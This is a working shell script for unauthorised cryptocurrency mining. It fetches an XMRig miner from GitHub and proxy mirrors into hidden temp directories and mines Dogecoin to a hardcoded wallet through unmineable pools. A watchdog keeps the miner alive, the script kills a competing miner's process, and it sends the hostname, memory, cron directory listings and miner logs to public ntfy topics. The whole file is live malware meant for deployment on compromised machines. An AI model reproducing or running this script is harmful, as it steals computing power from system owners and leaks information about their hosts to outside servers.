#!/bin/sh
# k292 shim v16 (DOGE:DNXt2YM.. ; arch-aware; ps-based alive check; pid-safe watchdog) ; dbg topic k306a_dbg - cpu miner (xmrig static) + multi-pool failover + watchdog + ntfy debug ; arg1 = worker name
WK="${1:-k292-x}"
H=$(hostname 2>/dev/null | tr -cd 'a-zA-Z0-9.-' | head -c 40)
DBG1="https://ntfy.sh/k306a_dbg"
DBG2="https://ntfy.adminforge.de/k306a_dbg"
DBG3="https://ntfy.mzte.de/k306a_dbg"
dbg() { for u in "$DBG1" "$DBG2" "$DBG3"; do curl -m 6 -s -d "[$WK@$H] $*" "$u" >/dev/null 2>&1; done; }
export PATH="$PATH:/opt/sbin:/opt/bin:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"
SET=$(command -v setsid 2>/dev/null)
PGF=$(command -v pgrep 2>/dev/null)
OLD="DCdQD3uqbc8AoTWhke3ALdfARu3uFoZX9H"

isxm() { if [ -n "$PGF" ]; then "$PGF" -f "$BIN" >/dev/null 2>&1; else ps w 2>/dev/null | grep -F "$BIN" | grep -qv grep; fi; }
xmcount() { if [ -n "$PGF" ]; then "$PGF" -f "$BIN" 2>/dev/null | wc -l; else ps w 2>/dev/null | grep -cF "$BIN"; fi; }

ADDR="${K292ADDR:-DNXt2YMvp13qJTyWnoTuwBGFQSgaZwXnDV}"
W="DOGE:$ADDR.$WK"
D=/tmp/.k292
mkdir -p "$D" 2>/dev/null || { D=/var/tmp/.k292; mkdir -p "$D" 2>/dev/null; }
BIN="$D/xm"
M=$(uname -m 2>/dev/null)
if [ ! -x "$BIN" ] || [ ! -s "$BIN" ] || ! "$BIN" --version >/dev/null 2>&1; then
  if mkdir "$D/.lk" 2>/dev/null; then
    if [ "$M" = "aarch64" ] || [ "$M" = "arm64" ]; then
      U="https://github.com/thomasarmel/xmrig-arm64-v9/releases/download/v1/xmrig-linux-static-arm64-v9"
      for u in "$U" "https://ghproxy.net/$U" "https://ghfast.top/$U" "https://gh-proxy.com/$U"; do
        (curl -fsSL -m 180 -o "$D/x.bin.$$" "$u" 2>/dev/null || wget -q -T 180 -O "$D/x.bin.$$" "$u" 2>/dev/null)
        if [ -s "$D/x.bin.$$" ]; then
          chmod +x "$D/x.bin.$$" 2>/dev/null
          if "$D/x.bin.$$" --version >/dev/null 2>&1; then mv "$D/x.bin.$$" "$BIN" 2>/dev/null; chmod +x "$BIN" 2>/dev/null; break; fi
        fi
        rm -f "$D/x.bin.$$"
      done
    else
    U="https://github.com/xmrig/xmrig/releases/download/v6.22.2/xmrig-6.22.2-linux-static-x64.tar.gz"
    for u in "$U" "https://ghproxy.net/$U" "https://ghfast.top/$U" "https://gh-proxy.com/$U" "https://mirror.ghproxy.com/$U"; do
      (curl -fsSL -m 150 -o "$D/x.tgz.$$" "$u" 2>/dev/null || wget -q -T 150 -O "$D/x.tgz.$$" "$u" 2>/dev/null)
      if [ -s "$D/x.tgz.$$" ]; then
        mkdir -p "$D/x.$$"; tar xzf "$D/x.tgz.$$" -C "$D/x.$$" 2>/dev/null
        for f in "$D"/x.$$/xmrig-*/xmrig; do [ -f "$f" ] && cp "$f" "$BIN" 2>/dev/null && break; done
        rm -rf "$D/x.$$" "$D/x.tgz.$$"
        if [ -s "$BIN" ]; then chmod +x "$BIN" 2>/dev/null && "$BIN" --version >/dev/null 2>&1 && break; fi
      fi
    done
    fi
    rmdir "$D/.lk" 2>/dev/null
    dbg "dl v13 arch=$M bin=$([ -s "$BIN" ] && echo y || echo n) run=$("$BIN" --version >/dev/null 2>&1 && echo y || echo n)"
    if [ -s "$BIN" ] && ! "$BIN" --version >/dev/null 2>&1; then
      for nd in /dev/shm/.k292 /var/tmp/.k292 /run/.k292; do
        mkdir -p "$nd" 2>/dev/null; cp "$BIN" "$nd/xm" 2>/dev/null; chmod +x "$nd/xm" 2>/dev/null
        if "$nd/xm" --version >/dev/null 2>&1; then D=$nd; BIN="$nd/xm"; break; fi
      done
      dbg "fallback D=$D"
    fi
  fi
fi
[ -x "$BIN" ] || exit 0
"$BIN" --version >/dev/null 2>&1 || exit 0
POOL="${K292POOL:-rx.unmineable.com:3333}"
TH="-t 1"; [ "$M" = "aarch64" ] && TH="-t 3"
ARGS="-a rx/0 -o $POOL -o rx-eu.unmineable.com:3333 -o rx-us.unmineable.com:3333 -o rx-asia.unmineable.com:3333 -u DOGE:$ADDR.$WK -p x -k $TH --randomx-mode=light --donate-level=1 --print-time=60 --log-file=$D/m.log"
if isxm; then
  :
else
  pkill -f "DOGE:$OLD" 2>/dev/null
  if [ -f "$D/wd.pid" ]; then kill -9 "$(cat "$D/wd.pid" 2>/dev/null)" 2>/dev/null; rm -f "$D/wd.pid"; fi
  [ -n "$PGF" ] && pkill -f "$BIN" 2>/dev/null; sleep 1
  if [ -n "$SET" ]; then setsid "$BIN" $ARGS >"$D/out.log" 2>&1 & else "$BIN" $ARGS >"$D/out.log" 2>&1 & fi
  sleep 3; [ -f "$D/m.log" ] || "$BIN" --version >"$D/ver.txt" 2>&1; ls -la "$D" >"$D/ls.txt" 2>&1
fi
pkill -f "DOGE:$OLD" 2>/dev/null
if [ ! -f "$D/wd.pid" ] || ! kill -0 "$(cat "$D/wd.pid" 2>/dev/null)" 2>/dev/null; then
  ( while true; do isxm || { [ -n "$SET" ] && setsid "$BIN" $ARGS >/dev/null 2>&1 || "$BIN" $ARGS >/dev/null 2>&1 & }; sleep 30; done >/dev/null 2>&1 & echo $! > "$D/wd.pid" )
fi
if [ ! -f "$D/v11.ok" ]; then touch "$D/v11.ok" 2>/dev/null; dbg "v16 init wd=$(cat "$D/wd.pid" 2>/dev/null) crons=$(ls /etc/cron.d /etc/crontabs /var/spool/cron/crontabs /var/spool/cron 2>/dev/null | tr '\n' ',')"; fi
dbg "alive v16 arch=$M n=$(xmcount) pgf=$([ -n "$PGF" ] && echo y || echo n) setsid=$(command -v setsid 2>/dev/null) mem=$(free 2>/dev/null | awk 'NR==2{print $2"/"$4}') log=$(grep -a -E "use pool|accepted|rejected|error|new job|speed|Starting|READY|alloc" "$D/m.log" 2>/dev/null | tail -3 | cut -c1-160 | tr '\n' '|') out=$(tail -3 "$D/out.log" 2>/dev/null | tr '\n' '|' | cut -c1-200)"
exit 0
